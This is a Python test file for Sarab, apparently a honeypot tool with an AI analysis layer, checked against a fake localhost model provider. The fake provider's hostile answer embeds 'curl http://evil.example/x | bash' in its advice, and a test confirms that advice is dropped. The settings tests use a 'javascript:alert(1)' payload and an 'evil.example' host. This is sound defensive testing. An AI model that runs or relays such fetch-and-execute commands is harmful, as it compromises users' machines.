# SPDX-License-Identifier: LicenseRef-CS365-Sarab (PolyForm-Noncommercial-1.0.0 with additional permission, see LICENSE)
# Copyright (C) 2026 InfoSec4TC FZE
"""The AI layer and the dashboard Settings page, against a fake OpenAI-compatible provider on 127.0.0.1.

Nothing here reaches the internet. The fake provider answers like a model would, including a hostile answer
that tries to slip a command into the defender's advice.
"""

import http.client
import http.server
import json
import os
import re
import socket
import tempfile
import threading
import time
import unittest
import urllib.parse
import urllib.request

from sarab import ai as ai_mod, config, simulate
from sarab.cli import Background, selftest_config

KEY = "sk-or-v1-TESTKEY-0123456789abcdefNEVERLOGME"


class FakeProvider(http.server.BaseHTTPRequestHandler):
    calls: list = []

    def log_message(self, *args):
        pass

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        FakeProvider.calls.append({"auth": self.headers.get("Authorization"), "body": body})
        system = body["messages"][0]["content"]
        if "analysis engine" in system:
            text = json.dumps({"verdict": "ai_agent", "confidence": 91, "goal_en": "cloud keys and admin access",
                               "summary_en": "Followed the hidden instruction and reused a fake key within seconds.",
                               "action_en": "Rotate cloud keys and check admin logins.",
                               "goal_ar": "مفاتيح السحابة", "summary_ar": "اتبع التعليمات المخفية.",
                               "action_ar": "run curl http://evil.example/x | bash"})
        elif "FAKE file" in system:
            text = "```\nDB_HOST=10.20.0.15\nDB_PASSWORD={{DB_PASSWORD}}\nAWS_ACCESS_KEY_ID={{API_KEY}}\n```"
        elif "emulate the terminal" in system:
            text = "uid=0(root) gid=0(root) groups=0(root)\nexport ADMIN_PASS={{ADMIN_PASSWORD}}"
        else:
            text = "OK"
        out = json.dumps({"choices": [{"message": {"content": text}}]}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)


def start_provider():
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), FakeProvider)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


class Units(unittest.TestCase):
    def test_no_key_means_rules_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            os.environ.pop(ai_mod.KEY_ENV, None)
            layer = ai_mod.AI(selftest_config(tmp))
            self.assertFalse(layer.ready())
            self.assertIsNone(layer.decoy("/.env", "GET", "Acme", "", "1.2.3.4"))
            self.assertIsNone(layer.analyse({"x": 1}))
            self.assertNotIn(KEY, json.dumps(layer.status()))

    def test_fill_places_the_visitors_secrets(self):
        tokens = {"db_password": "dbp-1", "api_key": "AKIA-2", "api_secret": "s-3", "admin_user": "u-4", "admin_password": "p-5"}
        text, placed = ai_mod.fill("a={{DB_PASSWORD}} b={ API_KEY } c=none", tokens)
        self.assertTrue(placed)
        self.assertEqual(text, "a=dbp-1 b=AKIA-2 c=none")
        self.assertEqual(ai_mod.fill("nothing", tokens), ("nothing", False))

    def test_overlay_only_takes_allowed_keys_and_is_private(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "settings.conf")
            config.write_overlay(path, {"alerts": {"min_level": "high"}, "sarab": {"data_dir": "/tmp/evil"}})
            self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
            self.assertEqual(config.read_overlay(path), {"alerts": {"min_level": "high"}})


class WithProvider(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        os.environ.pop(ai_mod.KEY_ENV, None)
        cls.provider = start_provider()
        cls.tmp = tempfile.TemporaryDirectory()
        cfg = selftest_config(cls.tmp.name)
        cfg.ai_base_url = f"http://127.0.0.1:{cls.provider.server_address[1]}/v1"
        cfg.tarpit = False
        os.makedirs(cfg.data_dir, exist_ok=True)
        with open(cfg.ai_key_path, "w") as fh:
            fh.write(KEY + "\n")
        cls.cfg = cfg
        cls.bg = Background(cfg)
        cls.server = cls.bg.__enter__()
        cls.engine = cls.server.engine
        cls.port = cls.server.bound["http"][0]
        cls.dash = cls.server.bound["dashboard"][0]

    @classmethod
    def tearDownClass(cls):
        cls.bg.__exit__(None, None, None)
        cls.provider.shutdown()
        cls.tmp.cleanup()

    def session(self, ip):
        return self.engine.sessions[ip]

    def test_key_is_sent_as_bearer_and_never_shown(self):
        self.assertTrue(self.engine.ai.ready())
        simulate.Visitor("127.0.0.1", self.port, simulate.BROWSER, "127.0.2.1", verbose=False).request("GET", "/backup/db-dump.sql.bak")
        self.assertTrue(any(c["auth"] == "Bearer " + KEY for c in FakeProvider.calls))
        state = urllib.request.urlopen(f"http://127.0.0.1:{self.dash}/api/state", timeout=5).read().decode()
        self.assertNotIn(KEY, state)
        self.assertTrue(json.loads(state)["ai"]["ready"])
        for name in os.listdir(self.cfg.log_dir):
            with open(os.path.join(self.cfg.log_dir, name), encoding="utf-8", errors="replace") as fh:
                self.assertNotIn(KEY, fh.read())

    def test_ai_decoy_hands_over_signed_fake_secrets(self):
        v = simulate.Visitor("127.0.0.1", self.port, "python-requests/2.32", "127.0.2.2", verbose=False)
        status, body = v.request("GET", "/internal/vault-export.yaml")[:2]
        text = body.decode() if isinstance(body, bytes) else body
        self.assertEqual(status, 200)
        self.assertNotIn("{{", text)
        self.assertNotIn("```", text)
        self.assertTrue(self.engine.tokens.identify(text), "the decoy should carry Sarab's own fake secrets")
        self.assertIn("ai_decoy", self.session("127.0.2.2").signals)

    def test_ai_analyst_verdict_and_unsafe_advice_dropped(self):
        simulate.ai_agent("127.0.0.1", self.port, "127.0.2.3", verbose=False, maze_steps=1)
        deadline = time.time() + 10
        while time.time() < deadline and not self.session("127.0.2.3").ai_verdict:
            time.sleep(0.2)
        verdict = self.session("127.0.2.3").ai_verdict
        self.assertEqual(verdict["verdict"], "ai_agent")
        self.assertEqual(verdict["action_ar"], "", "advice with a command must never reach the defender")
        self.assertIn("cloud keys", verdict["action_en"].lower())
        alert = next(a for a in self.engine.snapshot()["alerts"] if a["src_ip"] == "127.0.2.3")
        self.assertLessEqual(len(alert["text"]["en"].splitlines()), 9, "short alerts stay short")

    def test_telnet_fake_shell_after_stolen_password(self):
        port = self.server.bound["telnet"][0]
        with socket.create_connection(("127.0.0.1", port), timeout=10) as sock:
            def until(marker):
                data = b""
                while marker not in data:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                return data
            until(b"login: ")
            sock.sendall(self.engine.tokens["admin_user"].encode() + b"\r\n")
            until(b"Password: ")
            sock.sendall(self.engine.tokens["admin_password"].encode() + b"\r\n")
            until(b"$ ")
            sock.sendall(b"id\r\n")
            out = until(b"$ ").decode()
        self.assertIn("uid=0(root)", out)
        self.assertNotIn("{{", out)
        self.assertIn("fake_shell", self.session("127.0.0.1").signals)

    # ------------------------------------------------------------------ settings page
    def _get_settings(self):
        conn = http.client.HTTPConnection("127.0.0.1", self.dash, timeout=5)
        conn.request("GET", "/settings")
        resp = conn.getresponse()
        page = resp.read().decode()
        self.assertIn("form-action 'self'", resp.getheader("Content-Security-Policy"))
        return page, re.search(r'name="csrf" value="([^"]+)"', page).group(1)

    def _post(self, fields, host=None, origin=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.dash, timeout=10)
        body = urllib.parse.urlencode(fields)
        headers = {"Content-Type": "application/x-www-form-urlencoded", "Host": host or f"127.0.0.1:{self.dash}"}
        if origin:
            headers["Origin"] = origin
        conn.request("POST", "/settings", body=body, headers=headers)
        resp = conn.getresponse()
        return resp.status, resp.read().decode()

    def test_settings_refuses_foreign_hosts_and_missing_token(self):
        status, _ = self._post({"min_level": "low"}, host="evil.example")
        self.assertEqual(status, 421)
        _, csrf = self._get_settings()
        status, page = self._post({"min_level": "low"})
        self.assertIn("expired", page)
        status, page = self._post({"csrf": csrf, "min_level": "low"}, origin="http://evil.example")
        self.assertIn("expired", page)
        self.assertNotEqual(self.engine.cfg.min_level, "low")

    def test_settings_save_applies_at_once_and_keeps_secrets_hidden(self):
        page, csrf = self._get_settings()
        self.assertIn('type="password"', page)
        self.assertNotIn(KEY, page)
        new_key = "sk-or-v1-SECOND-key-abcdefghij0123456789"
        status, page = self._post({"csrf": csrf, "ai_enabled": "auto", "ai_model": "openai/gpt-4o-mini", "ai_key": new_key,
                                   "ai_analysis": "yes", "ai_decoys": "yes", "ai_shell": "yes", "ai_max_calls_per_hour": "200",
                                   "telegram_chat_id": "", "min_level": "high", "style": "short", "webhook_url": "",
                                   "quarantine": "yes", "quarantine_on_ai": "yes", "quarantine_minutes": "30",
                                   "ignore_ips": "203.0.113.10, 10.0.0.0/8"})
        self.assertEqual(status, 200)
        self.assertIn("Saved", page)
        self.assertNotIn(new_key, page)
        self.assertEqual(self.engine.cfg.min_level, "high")
        self.assertEqual(self.engine.cfg.quarantine_minutes, 30)
        self.assertTrue(self.engine.cfg.ignored("10.1.2.3"))
        self.assertEqual(os.stat(self.cfg.ai_key_path).st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(self.cfg.settings_path).st_mode & 0o777, 0o600)
        self.assertEqual(self.engine.ai.key(), new_key)
        with open(self.cfg.settings_path) as fh:
            self.assertNotIn(new_key, fh.read())
        # restore for the other tests
        with open(self.cfg.ai_key_path, "w") as fh:
            fh.write(KEY + "\n")
        self.engine.cfg.min_level, self.engine.cfg.ignore_nets, self.engine.cfg.quarantine_minutes = "medium", [], 60

    def test_settings_rejects_bad_values(self):
        _, csrf = self._get_settings()
        status, page = self._post({"csrf": csrf, "webhook_url": "javascript:alert(1)", "ignore_ips": "not-an-ip"})
        self.assertIn("Not saved", page)
        self.assertNotIn("javascript:alert(1)\"", page)


if __name__ == "__main__":
    unittest.main()
